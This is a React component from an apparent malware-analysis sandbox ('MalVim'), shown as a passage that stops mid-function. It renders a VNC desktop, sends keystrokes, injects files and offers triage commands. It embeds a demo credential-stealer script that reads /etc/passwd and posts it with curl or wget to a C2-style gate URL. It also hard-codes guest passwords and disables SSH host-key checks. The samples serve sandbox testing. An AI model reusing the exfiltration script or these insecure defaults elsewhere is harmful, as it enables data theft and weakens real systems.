import React, { useEffect, useRef, useState, useCallback, useMemo } from 'react';
import { createPortal } from 'react-dom';
import {
  Monitor,
  Maximize2,
  Minimize2,
  Keyboard,
  Camera,
  PlusCircle,
  Layers,
  RefreshCw,
  Wifi,
  Terminal,
  AlertCircle,
  AlertTriangle,
  Check,
  UploadCloud,
  CheckCircle2,
  FileUp,
  Download,
  Copy,
  ChevronDown,
  ShieldCheck,
  Bookmark,
} from 'lucide-react';
import RFB from '@novnc/novnc';
import { useTelemetryContext } from '../../context/TelemetryContext';

interface VncDeckProps {
  vncUrl: string;
  isAirGapped: boolean;
  networkMode?: 'airgapped' | 'controlled_egress' | 'offline';
  timeRemainingSec: number;
  onExtendTime: (seconds?: number) => void;
  onPanic?: () => void;
  onTerminate?: () => void;
  onSwitchToManualStop?: () => void;
  isManualStop?: boolean;
  onFastForward?: () => void;
  onRestartTask?: () => void;
  onScreenshotTriggered?: (canvas: HTMLCanvasElement | null) => void;
  sessionId?: string;
  connectionMode?: 'demo' | 'live_ws';
  timeTravelTime?: number | null;
  keyframes?: Array<{
    index?: number;
    relative_sec: number;
    label?: string;
    data_uri?: string;
    data_url?: string;
  }>;
  onReturnToLive?: () => void;
  osProfile?: string;
  isPaused?: boolean;
  onPausedChange?: (paused: boolean) => void;
}

interface TerminalEntry {
  id: string;
  command: string;
  exitCode: number | null;
  stdout: string;
  stderr: string;
  error?: string;
  timestamp: string;
}

/**
 * Lightweight ANSI terminal escape sequence parser.
 * Converts ANSI color codes (\033[1;36m, \033[32m, \e[1;32m, etc.) to React colored spans.
 */
function renderAnsiText(rawText: string): React.ReactNode {
  if (!rawText) return null;
  const text = rawText.replace(/\x1b\[[0-9;]*[HJ]/g, '').replace(/\\033\[[0-9;]*[HJ]/g, '');
  const regex = /(\x1b\[[0-9;]*m|\\033\[[0-9;]*m|\\e\[[0-9;]*m)/g;
  const parts = text.split(regex);
  if (parts.length <= 1) return rawText;

  let currentClass = '';
  let isBold = false;
  const result: React.ReactNode[] = [];

  for (let i = 0; i < parts.length; i++) {
    const part = parts[i];
    const match = part.match(/(?:\x1b|\\033|\\e)\[([0-9;]*)m/);
    if (match) {
      const codes = match[1] ? match[1].split(';').map(Number) : [0];
      for (const code of codes) {
        if (code === 0) {
          currentClass = '';
          isBold = false;
        } else if (code === 1) {
          isBold = true;
        } else if (code === 30) {
          currentClass = 'text-slate-500';
        } else if (code === 31 || code === 91) {
          currentClass = 'text-rose-400';
        } else if (code === 32 || code === 92) {
          currentClass = 'text-emerald-400';
        } else if (code === 33 || code === 93) {
          currentClass = 'text-amber-400';
        } else if (code === 34 || code === 94) {
          currentClass = 'text-blue-400';
        } else if (code === 35 || code === 95) {
          currentClass = 'text-purple-400';
        } else if (code === 36 || code === 96) {
          currentClass = 'text-cyan-400';
        } else if (code === 37 || code === 97) {
          currentClass = 'text-slate-200';
        } else if (code === 90) {
          currentClass = 'text-slate-400';
        }
      }
    } else if (part) {
      const combinedClass = `${currentClass} ${isBold ? 'font-bold' : ''}`.trim();
      result.push(
        combinedClass ? (
          <span key={i} className={combinedClass}>
            {part}
          </span>
        ) : (
          part
        )
      );
    }
  }
  return result;
}

const SHIFTED_SYMBOL_MAP: Record<string, { keysym: number; code: string }> = {
  '!': { keysym: 0x0021, code: 'Digit1' },
  '@': { keysym: 0x0040, code: 'Digit2' },
  '#': { keysym: 0x0023, code: 'Digit3' },
  '$': { keysym: 0x0024, code: 'Digit4' },
  '%': { keysym: 0x0025, code: 'Digit5' },
  '^': { keysym: 0x005e, code: 'Digit6' },
  '&': { keysym: 0x0026, code: 'Digit7' },
  '*': { keysym: 0x002a, code: 'Digit8' },
  '(': { keysym: 0x0028, code: 'Digit9' },
  ')': { keysym: 0x0029, code: 'Digit0' },
  '_': { keysym: 0x005f, code: 'Minus' },
  '+': { keysym: 0x002b, code: 'Equal' },
  '{': { keysym: 0x007b, code: 'BracketLeft' },
  '}': { keysym: 0x007d, code: 'BracketRight' },
  '|': { keysym: 0x007c, code: 'Backslash' },
  ':': { keysym: 0x003a, code: 'Semicolon' },
  '"': { keysym: 0x0022, code: 'Quote' },
  '<': { keysym: 0x003c, code: 'Comma' },
  '>': { keysym: 0x003e, code: 'Period' },
  '?': { keysym: 0x003f, code: 'Slash' },
  '~': { keysym: 0x007e, code: 'Backquote' },
};

const UNSHIFTED_SYMBOL_MAP: Record<string, { keysym: number; code: string }> = {
  ' ': { keysym: 0x0020, code: 'Space' },
  '-': { keysym: 0x002d, code: 'Minus' },
  '=': { keysym: 0x003d, code: 'Equal' },
  '[': { keysym: 0x005b, code: 'BracketLeft' },
  ']': { keysym: 0x005d, code: 'BracketRight' },
  '\\': { keysym: 0x005c, code: 'Backslash' },
  ';': { keysym: 0x003b, code: 'Semicolon' },
  "'": { keysym: 0x0027, code: 'Quote' },
  ',': { keysym: 0x002c, code: 'Comma' },
  '.': { keysym: 0x002e, code: 'Period' },
  '/': { keysym: 0x002f, code: 'Slash' },
  '`': { keysym: 0x0060, code: 'Backquote' },
};

function typeTextIntoRfb(rfb: any, text: string): void {
  if (!rfb || !text) return;
  try {
    if (typeof rfb.clipboardPasteFrom === 'function') {
      rfb.clipboardPasteFrom(text);
    }
  } catch {
    // ignore clipboard sync errors; key injection still types into active X11/Windows control
  }
  for (let i = 0; i < text.length; i++) {
    const ch = text[i];
    if (ch === '\n' || ch === '\r') {
      if (ch === '\r' && text[i + 1] === '\n') continue;
      rfb.sendKey(0xff0d, 'Enter', true);
      rfb.sendKey(0xff0d, 'Enter', false);
      continue;
    }
    if (ch === '\t') {
      rfb.sendKey(0xff09, 'Tab', true);
      rfb.sendKey(0xff09, 'Tab', false);
      continue;
    }
    if (ch >= 'a' && ch <= 'z') {
      const code = `Key${ch.toUpperCase()}`;
      rfb.sendKey(ch.charCodeAt(0), code, true);
      rfb.sendKey(ch.charCodeAt(0), code, false);
      continue;
    }
    if (ch >= 'A' && ch <= 'Z') {
      const code = `Key${ch}`;
      rfb.sendKey(0xffe1, 'ShiftLeft', true);
      rfb.sendKey(ch.charCodeAt(0), code, true);
      rfb.sendKey(ch.charCodeAt(0), code, false);
      rfb.sendKey(0xffe1, 'ShiftLeft', false);
      continue;
    }
    if (ch >= '0' && ch <= '9') {
      const code = `Digit${ch}`;
      rfb.sendKey(ch.charCodeAt(0), code, true);
      rfb.sendKey(ch.charCodeAt(0), code, false);
      continue;
    }
    const shifted = SHIFTED_SYMBOL_MAP[ch];
    if (shifted) {
      rfb.sendKey(0xffe1, 'ShiftLeft', true);
      rfb.sendKey(shifted.keysym, shifted.code, true);
      rfb.sendKey(shifted.keysym, shifted.code, false);
      rfb.sendKey(0xffe1, 'ShiftLeft', false);
      continue;
    }
    const unshifted = UNSHIFTED_SYMBOL_MAP[ch];
    if (unshifted) {
      rfb.sendKey(unshifted.keysym, unshifted.code, true);
      rfb.sendKey(unshifted.keysym, unshifted.code, false);
      continue;
    }
    const keysym = ch.charCodeAt(0);
    rfb.sendKey(keysym, undefined, true);
    rfb.sendKey(keysym, undefined, false);
  }
}

export const VncDeck: React.FC<VncDeckProps> = ({
  vncUrl,
  isAirGapped,
  networkMode,
  timeRemainingSec,
  onExtendTime,
  onPanic,
  onTerminate,
  onSwitchToManualStop,
  isManualStop = false,
  onFastForward,
  onRestartTask,
  onScreenshotTriggered,
  sessionId,
  connectionMode = 'live_ws',
  timeTravelTime = null,
  keyframes = [],
  onReturnToLive,
  osProfile,
  isPaused: isPausedProp = false,
  onPausedChange,
}) => {
  const containerRef = useRef<HTMLDivElement>(null);
  const terminalEndRef = useRef<HTMLDivElement>(null);
  const drawerTerminalEndRef = useRef<HTMLDivElement>(null);
  const rfbRef = useRef<any>(null);
  const retryTimeoutRef = useRef<number | null>(null);
  const fileInputRef = useRef<HTMLInputElement>(null);
  const ingestedEventSeqsRef = useRef<Set<string>>(new Set());
  const hasAutoSwitchedRef = useRef<string | null>(null);

  const [connectionStatus, setConnectionStatus] = useState<
    'disconnected' | 'connecting' | 'connected'
  >('disconnected');
  const [scaleMode, setScaleMode] = useState<'fit' | 'native'>('fit');
  const [isFullscreen, setIsFullscreen] = useState(false);
  const [errorMessage, setErrorMessage] = useState<string | null>(null);
  const [screenshotSuccess, setScreenshotSuccess] = useState(false);
  const [retryAttempt, setRetryAttempt] = useState<number>(0);
  const [isDragging, setIsDragging] = useState(false);
  const [isInjecting, setIsInjecting] = useState(false);
  const [toastMessage, setToastMessage] = useState<string | null>(null);
  const [viewMode, setViewMode] = useState<'screen' | 'terminal'>('screen');
  const [isPaused, setIsPaused] = useState<boolean>(isPausedProp);
  const [isControlBusy, setIsControlBusy] = useState<boolean>(false);
  const [checkpoints, setCheckpoints] = useState<Array<{ tag: string; created_at?: string }>>([]);
  const [showPanicKillModal, setShowPanicKillModal] = useState<boolean>(false);
  const [screenshotLoadFailed, setScreenshotLoadFailed] = useState<boolean>(false);

  // Fetch persisted session micro-checkpoints on mount or session switch
  useEffect(() => {
    if (!sessionId || sessionId === 'standby') {
      setCheckpoints([]);
      return;
    }
    let isCancelled = false;
    fetch(`/api/v1/sessions/${sessionId}/checkpoints`)
      .then((res) => (res.ok ? res.json() : null))
      .then((data) => {
        if (!isCancelled && data && Array.isArray(data.checkpoints)) {
          setCheckpoints(data.checkpoints);
        }
      })
      .catch((err) => {
        console.debug('Failed loading session checkpoints:', err);
      });
    return () => {
      isCancelled = true;
    };
  }, [sessionId]);
  const [cmdInput, setCmdInput] = useState<string>('');
  const [isExecRunning, setIsExecRunning] = useState<boolean>(false);
  const [terminalEntries, setTerminalEntries] = useState<TerminalEntry[]>([]);
  const [isHumanSimActive, setIsHumanSimActive] = useState<boolean>(false);
  const [showQuickCmdDrawer, setShowQuickCmdDrawer] = useState<boolean>(false);
  const [showPastePopover, setShowPastePopover] = useState<boolean>(false);
  const [pasteText, setPasteText] = useState<string>('');
  const [showVmMoreMenu, setShowVmMoreMenu] = useState<boolean>(false);
  const [showPinNotePopover, setShowPinNotePopover] = useState<boolean>(false);
  const [pinnedNotes, setPinnedNotes] = useState<Array<{
    id: string;
    title: string;
    content: string;
    severity: string;
    author?: string;
    timestamp_anchor?: string;
    tags?: string[];
  }>>([]);
  const [pinNoteTitle, setPinNoteTitle] = useState<string>('');
  const [pinNoteContent, setPinNoteContent] = useState<string>('');
  const [pinNoteSeverity, setPinNoteSeverity] = useState<'critical' | 'high' | 'medium' | 'info'>('high');
  const [pinNoteTags, setPinNoteTags] = useState<string>('triage, observation');
  const [isSavingPinNote, setIsSavingPinNote] = useState<boolean>(false);
  const [pinNoteError, setPinNoteError] = useState<string | null>(null);
  const [isDirectAccessOpen, setIsDirectAccessOpen] = useState<boolean>(false);
  const [copiedSsh, setCopiedSsh] = useState<boolean>(false);
  const [bridgeStatus, setBridgeStatus] = useState<{
    protocol: 'ssh' | 'rdp';
    host: string;
    port: number;
    user: string;
    password_hint: string;
    reachable: boolean;
  } | null>(null);
  const [bridgeLoading, setBridgeLoading] = useState<boolean>(false);
  const directAccessRef = useRef<HTMLDivElement>(null);
  const pastePopoverRef = useRef<HTMLDivElement>(null);
  const vmMoreMenuRef = useRef<HTMLDivElement>(null);
  const pinNoteRef = useRef<HTMLDivElement>(null);
  const scaleModeRef = useRef<'fit' | 'native'>(scaleMode);
  useEffect(() => {
    scaleModeRef.current = scaleMode;
  }, [scaleMode]);

  const isWindowsGuest = useMemo(
    () => String(osProfile || '').toLowerCase().includes('win'),
    [osProfile]
  );

  const fetchBridgeStatus = useCallback(async () => {
    if (!sessionId || sessionId === 'standby') {
      setBridgeStatus(null);
      return;
    }
    setBridgeLoading(true);
    try {
      const resp = await fetch(`/api/v1/sessions/${sessionId}/connect/status`);
      if (resp.ok) {
        const data = await resp.json();
        setBridgeStatus(data);
      }
    } catch {
      // ignore probe failure
    } finally {
      setBridgeLoading(false);
    }
  }, [sessionId]);

  // Close direct access popup on click outside + live probe while open
  useEffect(() => {
    const handleClickOutside = (e: MouseEvent) => {
      if (directAccessRef.current && !directAccessRef.current.contains(e.target as Node)) {
        setIsDirectAccessOpen(false);
      }
    };
    if (isDirectAccessOpen) {
      document.addEventListener('mousedown', handleClickOutside);
      fetchBridgeStatus();
      const iv = window.setInterval(fetchBridgeStatus, 4000);
      return () => {
        document.removeEventListener('mousedown', handleClickOutside);
        window.clearInterval(iv);
      };
    }
    return () => {
      document.removeEventListener('mousedown', handleClickOutside);
    };
  }, [isDirectAccessOpen, fetchBridgeStatus]);

  const handleDownloadRdp = () => {
    if (!sessionId || sessionId === 'standby') {
      showToast('Direct RDP requires an active detonation session');
      return;
    }
    const link = document.createElement('a');
    link.href = `/api/v1/sessions/${sessionId}/connect/rdp`;
    link.download = `openware-${sessionId}.rdp`;
    document.body.appendChild(link);
    link.click();
    document.body.removeChild(link);
    showToast('Downloaded .RDP profile (127.0.0.1 · User: Administrator / Pass: malvim)');
    setIsDirectAccessOpen(false);
  };

  const handleCopySsh = async () => {
    if (!sessionId || sessionId === 'standby') {
      showToast('Direct SSH requires an active detonation session');
      return;
    }
    let cmd = `ssh -p ${bridgeStatus?.port || 2200} -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null root@127.0.0.1`;
    try {
      const resp = await fetch(`/api/v1/sessions/${sessionId}/connect/ssh`);
      if (resp.ok) {
        const data = await resp.json();
        cmd = data.ssh_command || cmd;
      }
    } catch {
      // use fallback command
    }
    try {
      await navigator.clipboard.writeText(cmd);
    } catch {
      // clipboard blocked fallback
    }
    setCopiedSsh(true);
    setTimeout(() => setCopiedSsh(false), 2000);
    showToast(`Copied SSH Command (${cmd}) · Password: ${bridgeStatus?.password_hint || 'malvim'}`);
  };

  const {
    setShowDetonateModal,
    setDetonateModalInitialTab,
    switchSession,
    events = [],
    session,
    effectiveTime = 0,
    terminateSession,
    switchToManualStop: ctxSwitchToManual,
  } = useTelemetryContext();
  const sampleName = session?.sample?.name || 'sample';
  const isWindows = Boolean(osProfile?.toLowerCase().includes('win'));
  const isSessionTerminalRef = useRef<boolean>(false);
  isSessionTerminalRef.current =
    session?.status === 'completed' || session?.status === 'terminating';

  const isTimedSession = !isManualStop && !session?.isManualStop && (timeRemainingSec > 0 || (session?.timeRemainingSec !== undefined && session.timeRemainingSec > 0));
  const showTeardownWarning =
    isTimedSession &&
    sessionId !== 'standby' &&
    (session?.status === 'interacting' || session?.status === 'running') &&
    timeRemainingSec <= 30 &&
    timeRemainingSec > 0;

  const triageActions = useMemo(() => {
    if (isWindows) {
      return [
        { label: '📁 Temp Files', cmd: 'dir $env:TEMP' },
        { label: '⚙️ Processes', cmd: 'Get-Process | Select-Object -First 25 Id,ProcessName,CPU' },
        { label: '🌐 TCP Sockets', cmd: 'Get-NetTCPConnection -State Listen | Select-Object LocalAddress,LocalPort,OwningProcess' },
        { label: '🔑 Run Keys', cmd: 'Get-ItemProperty HKLM:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' },
        { label: '🛑 Kill Sample', cmd: `Stop-Process -Name "${sampleName.replace(/\\.[^/.]+$/, '')}" -Force -ErrorAction SilentlyContinue` },
      ];
    }
    return [
      { label: '📁 /tmp Files', cmd: 'ls -la /tmp' },
      { label: '⚙️ Processes', cmd: 'ps aux' },
      { label: '🌐 Open Sockets', cmd: 'netstat -tlpn 2>/dev/null || ss -tulpn' },
      { label: '👤 Accounts', cmd: 'head -n 20 /etc/passwd' },
      { label: '🔑 Cron & Sched', cmd: 'ls -la /etc/cron* /var/spool/cron/crontabs 2>/dev/null' },
      { label: '🛑 Kill Sample', cmd: `pkill -9 -f "${sampleName}"` },
    ];
  }, [isWindows, sampleName]);

  const handleLaunchSample = async (sampleType: 'stealer' | 'miner' | 'eicar', targetOs: string) => {
    let name = 'credential_stealer.sh';
    let mime = 'application/x-sh';
    let content = `#!/bin/sh\n# MalVim: Credential Stealer & Exfiltration\necho "[*] Scanning system for credentials..."\nPASSWD_EXCERPT=$(head -n 10 /etc/passwd | base64 | tr -d '\\n')\nSYS_INFO=$(uname -a)\necho "[*] Exfiltrating reconnaissance data to C2 gate..."\nif command -v curl >/dev/null 2>&1; then\n  curl -s -X POST -d "host=\${SYS_INFO}&data=\${PASSWD_EXCERPT}" http://192.168.100.2:8080/gate.php || true\nelif command -v wget >/dev/null 2>&1; then\n  wget -q -O- --post-data="host=\${SYS_INFO}&data=\${PASSWD_EXCERPT}" http://192.168.100.2:8080/gate.php || true\nfi\necho "exfil_success" > /tmp/.session_token\necho "[+] Exfiltration payload executed."\n`;

    if (sampleType === 'miner') {
      name = 'crypto_miner_sim.sh';
      content = `#!/bin/sh\n# MalVim: Cryptomining & High-CPU Worker (T1496 / T1071)\necho "[*] Initializing mining worker routine..."\ncat << 'EOF' > /tmp/xmrig_worker.sh\n#!/bin/sh\necho "[*] Connecting to pool: stratum+tcp://pool.supportxmr.com:3333"\nfor i in $(seq 1 15); do\n  echo "[$(date '+%H:%M:%S')] Submitting hash share #$i..."\n  sleep 0.4\ndone\nEOF\nchmod +x /tmp/xmrig_worker.sh\n/tmp/xmrig_worker.sh &\nwait\necho "[+] Mining simulation completed."\n`;
    } else if (sampleType === 'eicar') {
      name = 'eicar.com';
      mime = 'application/octet-stream';
      content = 'X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*';
    }

    const blob = new Blob([content], { type: mime });
    const file = new File([blob], name, { type: mime });
    const formData = new FormData();
    formData.append('file', file);
    formData.append('os_profile', targetOs);
    formData.append('timeout_sec', '120');
    formData.append('enable_network', 'true');
    formData.append('ram_mb', targetOs.startsWith('windows') ? '4096' : '2048');
    formData.append('smp_cores', '2');

    setToastMessage(`Spawning ${name} in ${targetOs}...`);
    try {
      const res = await fetch('/api/v1/sessions/detonate', { method: 'POST', body: formData });
      if (res.ok) {
        const data = await res.json();
        switchSession(
          data.session_id,
          {
            name,
            sizeBytes: blob.size,
            sha256: data.sha256 || 'calculating...',
            md5: data.md5 || 'calculating...',
            mimeType: mime,
            architecture: targetOs,
          },
          data.vnc_port,
          targetOs
        );
        return;
      }
    } catch {
      // offline fallback
    }
    setShowDetonateModal(true);
  };

  const activeKeyframe = useMemo(() => {
    if (!keyframes || keyframes.length === 0) return null;
    if (timeTravelTime !== null) {
      return keyframes.reduce((prev, curr) =>
        Math.abs(curr.relative_sec - timeTravelTime) < Math.abs(prev.relative_sec - timeTravelTime)
          ? curr
          : prev
      );
    }
    return keyframes[keyframes.length - 1];
  }, [timeTravelTime, keyframes]);

  const isArchivedReplay =
    Boolean(sessionId) &&
    sessionId !== 'standby' &&
    (connectionMode === 'demo' || timeTravelTime !== null || (connectionStatus === 'disconnected' && Boolean(keyframes && keyframes.length > 0)));

  const currentNoteAnchorSec = useMemo(() => {
    const raw =
      timeTravelTime !== null
        ? timeTravelTime
        : isArchivedReplay && activeKeyframe
        ? activeKeyframe.relative_sec
        : effectiveTime;
    return Number((Number.isFinite(raw) ? raw : 0).toFixed(1));
  }, [timeTravelTime, isArchivedReplay, activeKeyframe, effectiveTime]);

  useEffect(() => {
    if (!sessionId || sessionId === 'standby') {
      setPinnedNotes([]);
      setShowPinNotePopover(false);
      return;
    }
    let cancelled = false;
    fetch(`/api/v1/sessions/${encodeURIComponent(sessionId)}/notes`, {
      credentials: 'same-origin',
    })
      .then((res) => (res.ok ? res.json() : null))
      .then((data) => {
        if (!cancelled && data && Array.isArray(data.notes)) {
          setPinnedNotes(data.notes);
        }
      })
      .catch(() => {});
    return () => {
      cancelled = true;
    };
  }, [sessionId]);

  useEffect(() => {
    if (!showPinNotePopover) return;
    const handleOutside = (e: MouseEvent) => {
      if (pinNoteRef.current && !pinNoteRef.current.contains(e.target as Node)) {
        setShowPinNotePopover(false);
      }
    };
    document.addEventListener('mousedown', handleOutside);
    return () => document.removeEventListener('mousedown', handleOutside);
  }, [showPinNotePopover]);

  const handleCreatePinnedNote = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!sessionId || sessionId === 'standby') return;
    if (!pinNoteTitle.trim() || !pinNoteContent.trim()) {
      setPinNoteError('Title and observation content are required.');
      return;
    }
    setIsSavingPinNote(true);
    setPinNoteError(null);
    const parsedTags = pinNoteTags
      .split(',')
      .map((t) => t.trim())
      .filter(Boolean);
    const anchorStr = `T+${currentNoteAnchorSec.toFixed(1)}s`;
    try {
      const resp = await fetch(`/api/v1/sessions/${encodeURIComponent(sessionId)}/notes`, {
        method: 'POST',
        credentials: 'same-origin',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          title: pinNoteTitle.trim(),
          content: pinNoteContent.trim(),
          severity: pinNoteSeverity,
          tags: parsedTags,
          timestamp_anchor: anchorStr,
          keyframe_sec: currentNoteAnchorSec,
        }),
      });
      if (!resp.ok) {
        const errData = await resp.json().catch(() => ({}));
        throw new Error(errData.detail || `Failed to save note (${resp.status})`);
      }
      const data = await resp.json();
      if (data?.note) {
        setPinnedNotes((prev) => [data.note, ...prev]);
      }
      setPinNoteTitle('');
      setPinNoteContent('');
      setShowPinNotePopover(false);
      showToast(`Pinned note @ ${anchorStr}`);
    } catch (err: any) {
      setPinNoteError(err?.message || 'Failed to save pinned note');
    } finally {
      setIsSavingPinNote(false);
    }
  };

  const injectFile = async (file: File) => {
    setIsInjecting(true);
    const isWindows = Boolean(osProfile && osProfile.toLowerCase().includes('win'));
    const defaultDesktop = isWindows
      ? `C:\\Users\\analyst\\Desktop\\${file.name}`
      : `/root/Desktop/${file.name}`;
    try {
      if (sessionId && sessionId !== 'standby') {
        const formData = new FormData();
        formData.append('file', file);
        formData.append('target_path', defaultDesktop);
        const res = await fetch(`/api/v1/sessions/${sessionId}/inject_file`, {
          method: 'POST',
          body: formData,
        });
        if (!res.ok) {
          throw new Error(`Upload failed HTTP ${res.status}`);
        }
        const data = await res.json();
        setToastMessage(`⬇️ File "${file.name}" pushed to Guest Desktop (${data.path || defaultDesktop})`);
      } else {
        setToastMessage(`⬇️ File "${file.name}" staged for Desktop (${defaultDesktop})`);
      }
      setTimeout(() => setToastMessage(null), 4000);
    } catch (err: any) {
      setToastMessage(`Failed pushing ${file.name}: ${err?.message || 'Error'}`);
      setTimeout(() => setToastMessage(null), 4000);
    } finally {
      setIsInjecting(false);
      setIsDragging(false);
    }
  };

  const handleDragOver = (e: React.DragEvent) => {
    e.preventDefault();
    e.stopPropagation();
    setIsDragging(true);
  };

  const handleDragLeave = (e: React.DragEvent) => {
    e.preventDefault();
    e.stopPropagation();
    if (e.currentTarget.contains(e.relatedTarget as Node)) return;
    setIsDragging(false);
  };

  const handleDrop = (e: React.DragEvent) => {
    e.preventDefault();
    e.stopPropagation();
    setIsDragging(false);
    if (e.dataTransfer.files && e.dataTransfer.files.length > 0) {
      injectFile(e.dataTransfer.files[0]);
    }
  };

  const handleFileInputChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    if (e.target.files && e.target.files.length > 0) {
      injectFile(e.target.files[0]);
      e.target.value = '';
    }
  };

  const resolvedWsUrl = React.useMemo(() => {
    if (!vncUrl) return '';
    if (vncUrl.startsWith('ws://') || vncUrl.startsWith('wss://')) return vncUrl;
    if (vncUrl.startsWith('/') && typeof window !== 'undefined') {
      const wsProto = window.location.protocol === 'https:' ? 'wss:' : 'ws:';
      return `${wsProto}//${window.location.host}${vncUrl}`;
    }
    return '';
  }, [vncUrl]);

  const displayVncUrl = React.useMemo(
    () => (resolvedWsUrl || vncUrl).replace(/^wss?:\/\//, '').split('?')[0],
    [resolvedWsUrl, vncUrl]
  );

  // Connect to real QEMU RFB VNC WebSocket with auto-retry while VM boots
  const connectRFB = useCallback((isRetry = false) => {
    if (!containerRef.current) return;
    if (!resolvedWsUrl) {
      setConnectionStatus('disconnected');
      return;
    }

    if (!isRetry) {
      setRetryAttempt(0);
    }

    if (retryTimeoutRef.current) {
      clearTimeout(retryTimeoutRef.current);
      retryTimeoutRef.current = null;
    }

    // Clean up any existing RFB connection
    if (rfbRef.current) {
      try {
        rfbRef.current.disconnect();
      } catch {
        // ignore
      }
      rfbRef.current = null;
    }

    // Clear old container DOM nodes
    containerRef.current.innerHTML = '';

    try {
      setConnectionStatus('connecting');
      setErrorMessage(null);

      const rfb = new (RFB as any)(containerRef.current, resolvedWsUrl, {
        wsProtocols: ['binary'],
      });

      rfb.scaleViewport = scaleModeRef.current === 'fit';
      rfb.resizeSession = false;
      rfb.clipViewport = false;
      rfb.focusOnClick = true;

      rfb.addEventListener('connect', () => {
        setConnectionStatus('connected');
        setErrorMessage(null);
        setRetryAttempt(0);
        window.requestAnimationFrame(() => {
          window.dispatchEvent(new Event('resize'));
        });
      });

      rfb.addEventListener('disconnect', (e: any) => {
        rfbRef.current = null;
        if (isSessionTerminalRef.current) {
          setConnectionStatus('disconnected');
          return;
        }
        setRetryAttempt((prev) => {
          if (prev < 15) {
            setConnectionStatus('connecting');
            retryTimeoutRef.current = window.setTimeout(() => {
              connectRFB(true);
            }, 500);
            return prev + 1;
          }
          setConnectionStatus('disconnected');
          if (e?.detail?.clean === false) {
            setErrorMessage('VNC connection closed by hypervisor.');
          }
          return prev;
        });
      });

      rfb.addEventListener('securityfailure', () => {
        setConnectionStatus('disconnected');
        setErrorMessage('RFB security negotiation failed.');
      });

      rfbRef.current = rfb;
    } catch (err: any) {
      setConnectionStatus('disconnected');
      setErrorMessage(err?.message || 'Failed to initialize RFB client.');
    }
  }, [resolvedWsUrl]);

  useEffect(() => {
    const handleOutside = (e: MouseEvent) => {
      if (pastePopoverRef.current && !pastePopoverRef.current.contains(e.target as Node)) {
        setShowPastePopover(false);
      }
      if (vmMoreMenuRef.current && !vmMoreMenuRef.current.contains(e.target as Node)) {
        setShowVmMoreMenu(false);
      }
    };
    document.addEventListener('mousedown', handleOutside);
    return () => document.removeEventListener('mousedown', handleOutside);
  }, []);

  useEffect(() => {
    const el = containerRef.current;
    if (!el || typeof ResizeObserver === 'undefined') return;
    const ro = new ResizeObserver(() => {
      if (rfbRef.current && viewMode === 'screen') {
        rfbRef.current.scaleViewport = scaleModeRef.current === 'fit';
        window.dispatchEvent(new Event('resize'));
      }
    });
    ro.observe(el);
    return () => ro.disconnect();
  }, [viewMode]);

  useEffect(() => {
    if (viewMode === 'screen' && rfbRef.current) {
      rfbRef.current.scaleViewport = scaleMode === 'fit';
      window.requestAnimationFrame(() => {
        window.dispatchEvent(new Event('resize'));
      });
    }
  }, [viewMode, scaleMode]);

  useEffect(() => {
    if (
      connectionMode === 'live_ws' &&
      resolvedWsUrl &&
      sessionId &&
      sessionId !== 'standby' &&
      timeTravelTime === null
    ) {
      connectRFB();
    } else {
      setConnectionStatus('disconnected');
    }

    return () => {
      if (retryTimeoutRef.current) {
        clearTimeout(retryTimeoutRef.current);
      }
      if (rfbRef.current) {
        try {
          rfbRef.current.disconnect();
        } catch {
          // ignore
        }
        rfbRef.current = null;
      }
    };
  }, [connectionMode, vncUrl, sessionId, timeTravelTime, connectRFB]);

  // Handle Fullscreen Toggle
  const toggleFullscreen = () => {
    if (!containerRef.current) return;
    if (!document.fullscreenElement) {
      containerRef.current.requestFullscreen().then(() => setIsFullscreen(true)).catch(() => {});
    } else {
      document.exitFullscreen().then(() => setIsFullscreen(false)).catch(() => {});
    }
  };

  // Keyboard shortcut injectors into real RFB session
  const sendKeyCombo = (keysym: number, code: string) => {
    if (rfbRef.current && connectionStatus === 'connected') {
      rfbRef.current.sendKey(keysym, code);
    }
  };

  const sendCtrlC = () => {
    if (rfbRef.current && connectionStatus === 'connected') {
      // Key down Ctrl, key down C, key up C, key up Ctrl
      rfbRef.current.sendKey(0xffe3, 'ControlLeft', true);
      rfbRef.current.sendKey(0x0063, 'KeyC', true);
      rfbRef.current.sendKey(0x0063, 'KeyC', false);
      rfbRef.current.sendKey(0xffe3, 'ControlLeft', false);
    }
  };

  const handleCtrlAltDel = () => {
    if (rfbRef.current && connectionStatus === 'connected') {
      rfbRef.current.sendCtrlAltDel();
    }
  };

  // Capture real HTML5 Canvas screenshot
  const handleCaptureScreenshot = () => {
    const canvas = containerRef.current?.querySelector('canvas');
    if (canvas) {
      if (onScreenshotTriggered) {
        onScreenshotTriggered(canvas);
      }
      const link = document.createElement('a');
      link.download = `malvim_vnc_${Date.now()}.png`;
      link.href = canvas.toDataURL('image/png');
      link.click();
      setScreenshotSuccess(true);
      setTimeout(() => setScreenshotSuccess(false), 2000);
    }
  };

  const toggleScaleMode = () => {
    const nextMode = scaleMode === 'fit' ? 'native' : 'fit';
    setScaleMode(nextMode);
    if (rfbRef.current) {
      rfbRef.current.scaleViewport = nextMode === 'fit';
    }
  };

  const isLiveMode =
    connectionMode === 'live_ws' &&
    Boolean(sessionId) &&
    sessionId !== 'standby' &&
    timeTravelTime === null;

  useEffect(() => {
    setIsPaused(isPausedProp);
  }, [isPausedProp]);

  useEffect(() => {
    setIsPaused(false);
    onPausedChange?.(false);
    setCheckpoints([]);
    setTerminalEntries([]);
    setCmdInput('');
    setScreenshotLoadFailed(false);
    ingestedEventSeqsRef.current.clear();
  }, [sessionId]);

  useEffect(() => {
    terminalEndRef.current?.scrollIntoView({ behavior: 'smooth' });
    drawerTerminalEndRef.current?.scrollIntoView({ behavior: 'smooth' });
  }, [terminalEntries, viewMode, showQuickCmdDrawer]);

  // Default to Screen (noVNC) for all sessions so the live guest desktop is visible immediately
  useEffect(() => {
    if (!sessionId || sessionId === 'standby') return;
    const isUrlDetonation =
      sessionId.startsWith('sess_url_') ||
      session?.sample?.mimeType === 'text/uri-list' ||
      String(session?.sample?.name || '').startsWith('http://') ||
      String(session?.sample?.name || '').startsWith('https://');
    const switchKey = `${sessionId}:${connectionMode}:${isUrlDetonation ? 'url' : 'file'}`;
    if (hasAutoSwitchedRef.current === switchKey) return;
